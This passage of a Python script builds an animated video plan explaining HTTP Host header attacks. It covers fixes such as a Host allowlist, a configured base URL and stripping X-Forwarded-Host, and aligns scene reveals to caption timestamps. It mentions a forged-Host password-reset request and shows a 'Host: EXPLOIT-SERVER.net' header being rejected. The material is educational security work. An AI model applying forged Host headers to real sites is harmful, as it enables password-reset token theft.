        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "reveal"), ("row.3", "stamp"), ("stamp", "stamp")]),
        el("count", "CounterBoard", {
            "title": "COVERAGE",
            "stats": [{"label": "probes", "from": 0, "to": 6}, {"label": "header families", "from": 0, "to": 3},
                      {"label": "outbound fetches", "from": 0, "to": 1}],
        }, [("count.0", "count"), ("count.1", "reveal"), ("count.2", "stamp")]),
        el("rule", "RuleBanner", {
            "text": "Request a password reset with a forged Host", "tag": "CHECKLIST",
            "icon": "\uf00c", "color": "#8CCB9A",
        }, [("text", "wipe"), ("banner", "pulse")])],
    "flow": [("check", 6), ("probe", 3), ("steps", 2), ("hdr", 1), ("sign", 1), ("count", 1), ("rule", 1)],
    "plan_sources": [PWS, LAB_SSRF, LAB_CACHE],
}

# ============================================================================ 16
B16 = {
    "part": 5, "zone": "L/R SPLIT", "layout": "b16",
    "name": "Fixing the stack, hop by hop",
    "context": "ALLOWED_HOSTS · base_url · relative links · 403 invalid Host · Django · validate",
    "elements": [
        el("stack", "DanceBand", {
            "title": "The Routing Stack", "highlight": 2,
            "nodes": ["Browser", "Host: shop.example.com", "CDN cache", "Load balancer", "Back-end vhost", "Absolute URL"],
            "flaws": [{"at": 2, "label": "strip X-Forwarded-Host"}, {"at": 5, "label": "base_url"}],
        }, [("node.2", "pulse"), ("node.3", "pulse"), ("node.5", "pulse"), ("flaw.0", "stamp"), ("flaw.1", "stamp")]),
        el("lock", "LockBench", {
            "joints": [
                {"label": "CDN cache", "sub": "strip X-Forwarded-Host"},
                {"label": "Load balancer", "sub": "allowlisted upstreams"},
                {"label": "Absolute URL", "sub": "base_url"}],
            "transport": ["cache key includes scheme + host + path", "relative links only"],
            "identity": ["ALLOWED_HOSTS = ['shop.example.com']", "403 invalid Host"],
        }, [("joint.0", "snap"), ("joint.1", "snap"), ("joint.2", "snap"), ("transport.0", "reveal"), ("transport.1", "reveal"), ("identity.0", "reveal"), ("identity.1", "stamp")]),
        el("code", "CodePanel", {
            "title": "THE FIX", "language": "python",
            "lines": ["base_url = https://shop.example.com (config, not Host)", "relative links only",
                      "ALLOWED_HOSTS = ['shop.example.com']", "strip X-Forwarded-Host at the edge",
                      "route only to allowlisted upstreams"],
        }, [("line.0", "type"), ("line.1", "reveal"), ("line.2", "reveal"), ("line.3", "reveal"), ("line.4", "stamp")]),
        el("lanes", "FlowLanes", {
            "left": {"title": "config", "tone": "mint", "lines": ["base_url = https://shop.example.com", "relative links only", "ALLOWED_HOSTS"]},
            "right": {"title": "enforcement", "tone": "amber", "lines": ["403 invalid Host", "do not expose admin.internal on the public IP", "cache key includes scheme + host + path"]},
        }, [("left.0", "reveal"), ("left.1", "reveal"), ("right.0", "stamp"), ("right.1", "reveal"), ("right.2", "reveal")]),
        el("check", "Checklist", {
            "title": "HOP BY HOP",
            "rows": [{"text": "base_url = https://shop.example.com (config, not Host)"}, {"text": "relative links only"},
                     {"text": "ALLOWED_HOSTS = ['shop.example.com']"}, {"text": "strip X-Forwarded-Host at the edge"}],
        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "reveal"), ("row.3", "stamp")]),
        el("resp", "ResponsePanel", {
            "title": "FORGED HOST", "status": "403 invalid Host", "headers": ["Host: EXPLOIT-SERVER.net"],
            "lines": ["403 invalid Host"], "footer": "ALLOWED_HOSTS",
        }, [("status", "stamp"), ("header.0", "reveal"), ("line.0", "reveal")]),
        el("ev", "EvidenceTable", {
            "title": "THE FIX",
            "rows": [
                {"observed": "base URL", "means": "base_url = https://shop.example.com (config, not Host)", "tone": "ok"},
                {"observed": "Host", "means": "validate against an allowlist", "tone": "ok"},
                {"observed": "X-Forwarded-Host", "means": "strip at the edge", "tone": "ok"}],
        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "stamp")]),
        el("atom", "AtomicBench", {
            "gap": {"label": "Host check and cache write", "ms": "2"},
            "cards": [{"title": "cache key", "code": ["scheme + host + path"]},
                      {"title": "ALLOWED_HOSTS", "code": ["shop.example.com"]},
                      {"title": "X-Forwarded-Host", "code": ["strip at the edge"]}],
        }, [("gap", "reveal"), ("card.0", "stamp"), ("card.1", "reveal"), ("card.2", "reveal")]),
        el("rule", "RuleBanner", {
            "text": "base_url = https://shop.example.com (config, not Host)", "tag": "CONFIGURATION",
            "icon": "\uf023", "color": "#8CCB9A",
        }, [("text", "wipe"), ("banner", "pulse")])],
    "flow": [("stack", 3), ("lock", 4), ("code", 3), ("lanes", 2), ("check", 1), ("resp", 1), ("ev", 1), ("atom", 1), ("rule", 1)],
    "plan_sources": [PWS, TYPO3],
}

# ============================================================================ 17
B17 = {
    "part": 6, "zone": "FULL", "layout": "b17",
    "name": "Recap: one string picks the door",
    "context": "The Routing Stack · validate the header · configure the base URL",
    "elements": [
        el("stack", "DanceBand", {
            "title": "The Routing Stack", "highlight": 1,
            "nodes": ["Browser", "Host header", "CDN cache", "Load balancer", "Back-end vhost", "Absolute URL"],
        }, [("node.0", "reveal"), ("node.1", "reveal"), ("node.2", "reveal"), ("node.3", "reveal"), ("node.4", "reveal"), ("node.5", "stamp")]),
        el("check", "Checklist", {
            "title": "FOUR THINGS",
            "rows": [
                {"text": "1. Host is client input on every request"},
                {"text": "2. Absolute URLs built from Host leak tokens to the attacker"},
                {"text": "3. Cache and back end must read the same Host, or the cache is a weapon"},
                {"text": "4. Validate against an allowlist and configure one base URL"}],
        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "reveal"), ("row.3", "stamp")]),
        el("sign", "SignoffBoard", {
            "title": "RECAP", "rows": [
                {"n": "1", "text": "Host is client input on every request"},
                {"n": "2", "text": "Absolute URLs built from Host leak tokens to the attacker"},
                {"n": "3", "text": "Validate against an allowlist"},
                {"n": "4", "text": "configure one base URL"}], "stamp": "FOUR CALLOUTS",
        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "reveal"), ("row.3", "stamp"), ("stamp", "stamp")]),
        el("actors", "ActorGraph", {
            "title": "ONE STRING, THREE READERS",
            "actors": [
                {"id": "client", "label": "client", "sub": "Host header"},
                {"id": "cache", "label": "cache"},
                {"id": "lb", "label": "Load balancer"},
                {"id": "app", "label": "app"}],
            "edges": [{"from": "client", "to": "cache", "label": "Host"}, {"from": "client", "to": "lb", "label": "Host"},
                      {"from": "client", "to": "app", "label": "Host", "flag": True}],
        }, [("actor.0", "reveal"), ("actor.1", "reveal"), ("actor.2", "reveal"), ("actor.3", "reveal"),
            ("edge.0", "reveal"), ("edge.1", "reveal"), ("edge.2", "stamp")]),
        el("count", "CounterBoard", {
            "title": "THE RECAP",
            "stats": [{"label": "client inputs", "from": 0, "to": 1}, {"label": "readers", "from": 0, "to": 3},
                      {"label": "disagreements", "from": 0, "to": 1}],
        }, [("count.0", "reveal"), ("count.1", "count"), ("count.2", "stamp")]),
        el("stamp", "StampCard", {"stamp": "VALIDATE THE HEADER", "sub": "configure the base URL"}, [("stamp", "stamp")]),
        el("src", "SourceRail", {
            "title": "SOURCES",
            "sources": [{"name": "PortSwigger", "date": "HTTP Host header attacks", "tag": "topic"},
                        {"name": "NVD", "date": "CVE-2017-8295", "tag": "wordpress"},
                        {"name": "PortSwigger Research", "date": "9 August 2018", "tag": "kettle"}],
        }, [("src.0", "reveal"), ("src.1", "reveal"), ("src.2", "reveal")]),
        el("rule", "RuleBanner", {
            "text": "all flaw markers cleared", "tag": "RECAP", "icon": "\uf00c", "color": "#8CCB9A",
        }, [("text", "wipe"), ("banner", "pulse")])],
    "flow": [("stack", 3), ("check", 2), ("sign", 2), ("actors", 1), ("count", 1), ("stamp", 1), ("src", 1), ("rule", 1)],
    "plan_sources": [PWS, NVD_WP, KETTLE],
}

BLOCKS = [B01, B02, B03, B04, B05, B06, B07, B08, B09,
          B10, B11, B12, B13, B14, B15, B16, B17]

# ---------------------------------------------------------------- focus gates

FAM_KEYS = ("rows", "lines", "steps", "events", "cards", "nodes", "scopes", "sources", "stats",
            "chips", "bars", "joints", "probes", "hops", "pairs", "cookies", "lanes", "actors",
            "stops", "segments", "variants", "options", "notes", "claims", "flaws", "items")
FAM_PREFIX = {"rows": "row", "lines": "line", "steps": "step", "events": "card", "cards": "card",
              "nodes": "node", "scopes": "scope", "sources": "src", "stats": "count", "chips": "chip",
              "bars": "bar", "joints": "joint", "probes": "probe", "hops": "hop", "pairs": "pair",
              "cookies": "cookie", "lanes": "lane", "actors": "actor", "stops": "stop",
              "segments": "seg", "variants": "variant", "options": "option", "notes": "note",
              "claims": "claim", "flaws": "flaw"}
SINGLE = {
    "masthead": ["ArticleCard"], "date": ["ArticleCard", "VendorNotice"], "headline": ["ArticleCard"],
    "url": ["BrowserPage", "FragmentViewer", "UrlInspector", "BrowserExchange", "RepeaterTabs"],
    "title": ["BrowserPage", "LabCard", "VendorNotice", "LockBench", "SessionTable"],
    "difficulty": ["LabCard"], "blurb": ["LabCard"], "creds": ["LabCard"], "cta": ["LabCard"],
    "token": ["TokenCard", "GateScene"], "note": ["TokenCard", "RepeaterTabs"], "string": ["TokenCard"],
    "table": ["HttpHistory", "StatusTable"], "edit": ["RequestEditor"], "status": ["ResponsePanel"],
    "body": ["ResponsePanel"], "request": ["BrowserExchange"], "response": ["BrowserExchange"],
    "band": ["DanceBand"], "key": ["KeyringScene"], "blocked": ["KeyringScene"], "ring": ["KeyringScene"],
    "scene": ["KeyringScene"], "slot": ["GateScene", "SubstateTimeline"], "id": ["GateScene"],
    "banner": ["GateScene", "RuleBanner"], "claims": ["ClaimTable"], "jwt": ["JwtInspector"],
    "text": ["RuleBanner"], "gate": ["GateSimulator", "GateScene"], "lanes": ["FlowLanes"],
    "question": ["QuizCard"], "timer": ["QuizCard"], "answer": ["QuizCard"], "verdict": ["VerdictCard"],
    "reason": ["VerdictCard"], "detail": ["VerdictCard"], "left": ["DiffPanel"], "right": ["DiffPanel"],
    "target": ["CsrfFrame"], "iframe": ["CsrfFrame"], "state": ["CsrfFrame"], "result": ["CsrfFrame"],
    "quote": ["ResearchQuote"], "attribution": ["ResearchQuote"], "chain": ["KillChain", "RedirectChain"],
    "name": ["AttackCard"], "severity": ["AttackCard"], "precondition": ["AttackCard"], "impact": ["AttackCard"],
    "route": ["RouteScene"], "cmd": ["TerminalPanel"], "output": ["TerminalPanel"],
    "stamp": ["SignoffBoard", "StampCard"], "card": ["StampCard"], "surface": ["PeelCard"], "under": ["PeelCard"],
    "axis": ["TimelineBand"], "anchor": ["AnnotationLayer"], "spine": ["ProxyTimeline"],
    "hash": ["FragmentViewer"], "fragment": ["FragmentViewer"], "root": ["DnsZone"],
    "code": ["CodePanel"], "box": ["CodePanel"], "allow": ["ConsentSheet"], "path": ["TokenJourney"],
    "lock": ["Turnstile"], "single": ["Turnstile"], "multi": ["Turnstile"], "peek": ["SqlTrace"],
    "swap": ["SubstateTimeline"], "mail": ["SubstateTimeline"], "meter": ["LedgerBoard"],
    "callout": ["LedgerBoard"], "read": ["DualLane"], "write": ["DualLane"], "box": ["DualLane", "CodePanel"],
}


def gate_pool(e: dict) -> list[str]:
    typ = e["type"]
    d = e["data"]
    pool, fams = [], []
    for k in FAM_KEYS:
        if isinstance(d.get(k), list) and d[k]:
            fams.append(k)
    for k in fams:
        pool += [f"{FAM_PREFIX[k]}.{i}" for i in range(len(d[k]))]
    for g, types in SINGLE.items():
        if typ in types and g not in pool:
            pool.append(g)
    out = []
    for g in pool:
        if g not in out:
            out.append(g)
    return out


LIST_KEY = {
    "row": "rows", "line": "lines", "step": "steps", "card": "events", "event": "events",
    "node": "nodes", "scope": "scopes", "src": "sources", "count": "stats", "chip": "chips",
    "bar": "bars", "joint": "joints", "probe": "probes", "hop": "hops", "pair": "pairs",
    "cookie": "cookies", "lane": "lanes", "actor": "actors", "stop": "stops",
    "seg": "segments", "variant": "variants", "option": "options", "note": "notes",
    "claim": "claims", "flaw": "flaws", "item": "items", "l": "left", "r": "right",
}


def gate_text(e: dict, gate: str) -> str:
    """Text the named gate actually renders (used only for focus scoring).

    A gate with no text of its own (a structural target such as a route line)
    returns "" — never the element's title, which is rendered elsewhere and
    made the scorer believe a structural gate carried the spoken words.
    """
    d = e["data"]
    bits = []
    m = gate.rsplit(".", 1)
    if len(m) == 2 and m[1].isdigit():
        i = int(m[1])
        key = LIST_KEY.get(m[0])
        v = d.get(key) if key else None
        if isinstance(v, list) and i < len(v):
            row = v[i]
            bits += [str(x) for x in row.values()] if isinstance(row, dict) else [str(row)]
            return " ".join(bits)
        for k, v in d.items():
            if isinstance(v, list) and i < len(v):
                row = v[i]
                bits += [str(x) for x in row.values()] if isinstance(row, dict) else [str(row)]
        return " ".join(bits)
    field = {
        "url": "url", "title": "title", "headline": "headline", "masthead": "source",
        "kicker": "kicker", "date": "date", "blurb": "blurb", "creds": "creds",
        "cta": "cta", "text": "text", "quote": "quote", "attribution": "attribution",
        "question": "question", "token": "token", "note": "note", "stamp": "stamp",
        "sub": "sub", "surface": "surface", "under": "under", "verdict": "verdict",
        "reason": "reason", "detail": "detail", "status": "status", "cmd": "command",
        "gate": "gate", "slot": "slot", "banner": "banner", "id": "id", "root": "zone",
        "lock": "lock", "single": "single", "multi": "multi", "meter": "meter",
        "callout": "callout", "name": "name", "severity": "severity",
        "precondition": "precondition", "impact": "impact", "peek": "peek",
        "swap": "swap", "mail": "mail", "read": "read", "write": "write", "gap": "gap",
        "arc": "title", "body": "body", "code": "code",
        "difficulty": "difficulty", "answer": "answer", "timer": "timer", "path": "path",
    }.get(gate)
    if field and isinstance(d.get(field), str):
        bits.append(d[field])
    elif field and isinstance(d.get(field), dict):
        bits += [str(x) for x in d[field].values()]
    if gate == "output" and isinstance(d.get("output"), list):
        bits += [str(x) for x in d["output"]]
    return " ".join(bits)


def beat_counts() -> list[int]:
    parts, blocks = parse_script(HERE / SCRIPT)
    cues = parse_srt(HERE / "captions.srt")
    words = []
    for c in cues:
        ws = c["text"].split()
        span = max(0.05, c["end"] - c["start"])
        for i, w in enumerate(ws):
            words.append((norm(w), w, c["start"] + (i + 0.5) * span / len(ws)))
    dlg, spans, pos = [], [], 0
    from difflib import SequenceMatcher
    for b in blocks:
        dw = [w for w in b["dialogue"].split() if norm(w)]
        spans.append((pos, pos + len(dw), b))
        dlg += dw
        pos += len(dw)
    sm = SequenceMatcher(None, [norm(w) for w in dlg], [w[0] for w in words], autojunk=False)
    d2c = {}
    for a, bb, size in sm.get_matching_blocks():
        for off in range(size):
            d2c[a + off] = bb + off
    out = []
    for d0, d1, _b in spans:
        idx = [d2c[i] for i in range(d0, d1) if i in d2c]
        if not idx:
            raise SystemExit("block did not align to captions")
        dur = words[max(idx)][2] + 0.3 - (words[min(idx)][2] - 0.2)
        out.append(max(2, round(dur / 2.02)))
    for i, b in enumerate(blocks):
        if any(e["type"] == "QuizCard" for e in BLOCKS[i]["elements"]):
            out[i] = min(out[i], 11)
    return out


def spoken_want(beats_raw, words):
    want = []
    for b in beats_raw:
        ws = [w for w in words if b["t0"] <= (w["start"] + w["end"]) / 2 < b["t1"]]
        want.append({t for t in set().union(*[toks(w["w"]) for w in ws]) if len(t) >= 3 and t not in STOP}
                    if ws else set())
    return want


def score(gate: str, gtoks: set[str], want: set[str]) -> float:
    if not want:
        return 0.0
    return sum(1.0 for t in want if t in gtoks) / min(len(want), 4)


def assign_beats(block, slots, want):
    """Greedy word-timestamp focus assignment with full element coverage."""
    pools = {e["id"]: [g for g, _k in e["steps"]] for e in block["elements"]}
    gtext = {(e["id"], g): toks(gate_text(e, g)) for e in block["elements"] for g in pools[e["id"]]}
    n = len(slots)
    seq: list[tuple[str, str] | None] = [None] * n
    used: set[tuple[str, str]] = set()
    for k, (eid, g) in enumerate(block.get("fixed", [])):
        seq[k] = (eid, g)
        used.add((eid, g))
    free = [k for k in range(n) if seq[k] is None]
    # coverage: every element gets at least one beat, best-scoring available slot
    for eid in pools:
        if any(seq[k] and seq[k][0] == eid for k in range(n)):
            continue
        best = None
        for k in free:
            for g in pools[eid]:
                if (eid, g) in used:
                    continue
                s = score(g, gtext[(eid, g)], want[k])
                key = (s, -k, -pools[eid].index(g))
                if best is None or key > best[0]:
                    best = (key, k, g)
        if best is None:
            continue
        _, k, g = best
        seq[k] = (eid, g)
        used.add((eid, g))
        free.remove(k)
    # fill remaining slots with the best word-matching unused gate
    for k in free:
        best = None
        for eid in pools:
            for g in pools[eid]:
                if (eid, g) in used:
                    continue
                s = score(g, gtext[(eid, g)], want[k])
                key = (s, -pools[eid].index(g))
                if best is None or key > best[0]:
                    best = (key, eid, g)
        if best is None:
            raise SystemExit(f"{block['name']}: ran out of gates for beat {k + 1}")
        _, eid, g = best
        seq[k] = (eid, g)
        used.add((eid, g))
    return seq


SHOT_CYCLE = ["wide", "push-l", "push-r", "top", "drift", "bottom", "push-l", "wide"]
KIND_TRANS = {"sweep": "sweep", "stamp": "pulse", "snap": "pulse", "wipe": "sweep", "count": "pulse"}


def reveal_kind(gate: str, steps: dict) -> str:
    for g, kind in steps:
        if g == gate:
            return kind
    return "reveal"


def build_beats(block, times, words):
    n = len(times)
    want = spoken_want([{"t0": a, "t1": z} for a, z in times], words)
    seq = assign_beats(block, list(range(n)), want)
    steps = {e["id"]: e["steps"] for e in block["elements"]}
    beats = []
    prev = None
    seen = set()
    for i, (eid, gate) in enumerate(seq):
        kind = reveal_kind(gate, steps[eid])
        trans = KIND_TRANS.get(kind, "glide")
        if prev is not None and eid != prev and trans != "sweep":
            trans = "push"
        prev = eid
        if (eid, gate) in seen:
            raise SystemExit(f"{block['name']}: duplicate reveal {eid}:{gate}")
        seen.add((eid, gate))
        beats.append({"el": eid, "reveal": gate, "focus": gate, "kind": kind,
                      "shot": SHOT_CYCLE[i % len(SHOT_CYCLE)], "trans": trans})
    return beats


def main():
    counts = beat_counts()
    words = json.loads((HERE / "out/words.json").read_text())["words"]
    # block windows from captions (same alignment as emit_scenes) just to define
    # the silence/speech slots used for word-timestamp scoring; emit recomputes
    # exact boundaries later from the same captions.
    parts, sblocks = parse_script(HERE / SCRIPT)
    cues = parse_srt(HERE / "captions.srt")
    wl = []
    for c in cues:
        ws = c["text"].split()
        span = max(0.05, c["end"] - c["start"])
        for i, w in enumerate(ws):
            wl.append((norm(w), w, c["start"] + (i + 0.5) * span / len(ws)))
    dlg, spans, pos = [], [], 0
    from difflib import SequenceMatcher
    for b in sblocks:
        dw = [w for w in b["dialogue"].split() if norm(w)]
        spans.append((pos, pos + len(dw)))
        dlg += dw
        pos += len(dw)
    sm = SequenceMatcher(None, [norm(w) for w in dlg], [w[0] for w in wl], autojunk=False)
    d2c = {}
    for a, bb, size in sm.get_matching_blocks():
        for off in range(size):
            d2c[a + off] = bb + off
    windows = []
    for d0, d1 in spans:
        idx = [d2c[i] for i in range(d0, d1) if i in d2c]
        c0, c1 = min(idx), max(idx) + 1
        windows.append([max(0.0, wl[c0][2] - 0.2), wl[c1 - 1][2] + 0.3])
    runtime = cues[-1]["end"]
    windows[0][0] = 0.0
    windows[-1][1] = runtime
    for i in range(len(windows) - 1):
        boundary = (windows[i][1] + windows[i + 1][0]) / 2
        windows[i][1] = boundary
        windows[i + 1][0] = boundary

    plan_blocks = []
    for i, (b, n) in enumerate(zip(BLOCKS, counts), 1):
        frames = LAYOUTS[b["layout"]]
        if len(frames) != len(b["elements"]):
            raise SystemExit(f"{b['name']}: {len(b['elements'])} elements vs {len(frames)} frames")
        t0, t1 = windows[i - 1]
        ws = [w for w in wl if t0 <= w[2] <= t1]
        bounds = [t0]
        for k in range(1, n):
            want = t0 + (t1 - t0) * k / n
            near = min(ws, key=lambda w: abs(w[2] - want))
            bounds.append(near[2] if abs(near[2] - want) <= 0.7 else want)
        bounds.append(t1)
        bounds = [round(t * 60) / 60 for t in bounds]
        times = list(zip(bounds[:-1], bounds[1:]))
        order = list(b["elements"])
        if b.get("order"):
            byid = {e["id"]: e for e in order}
            order = [byid[i] for i in b["order"]]
        if b.get("front"):
            fe = next(e for e in order if e["id"] == b["front"])
            order.remove(fe)
            order.insert(1, fe)
        elements = []
        for e, f in zip(order, frames):
            elements.append({"id": e["id"], "type": e["type"], "frame": f, "data": e["data"]})
        beats = build_beats(b, times, words)
        plan_blocks.append({
            "part": b["part"], "zone": b["zone"], "name": b["name"], "layout": b["layout"],
            "context": b.get("context", ""), "elements": elements, "beats": beats,
            "plan_sources": b["plan_sources"],
        })
        print(f"  B{i:02d} el={len(elements):2d} beats={len(beats):2d}  {b['name'][:52]}")

    plan = {
        "script": SCRIPT, "captions": "captions.srt", "series": "HTTP HOST HEADER EXPLAINED",
        "version": 4,
        "standard": "SCALE: one scene per beat; 6-10 specialised components; every beat reveals new material; "
                    "stage strings trace to VISUAL or plan_sources; focus assigned from whisper word timestamps.",
        "blocks": plan_blocks,
    }
    out = HERE / "stage-plan-host.json"
    out.write_text(json.dumps(plan, indent=1, ensure_ascii=False) + "\n", encoding="utf-8")
    print(f"wrote {out}: blocks={len(plan_blocks)} "
          f"elements={sum(len(b['elements']) for b in plan_blocks)} beats={sum(len(b['beats']) for b in plan_blocks)}")


if __name__ == "__main__":
    main()
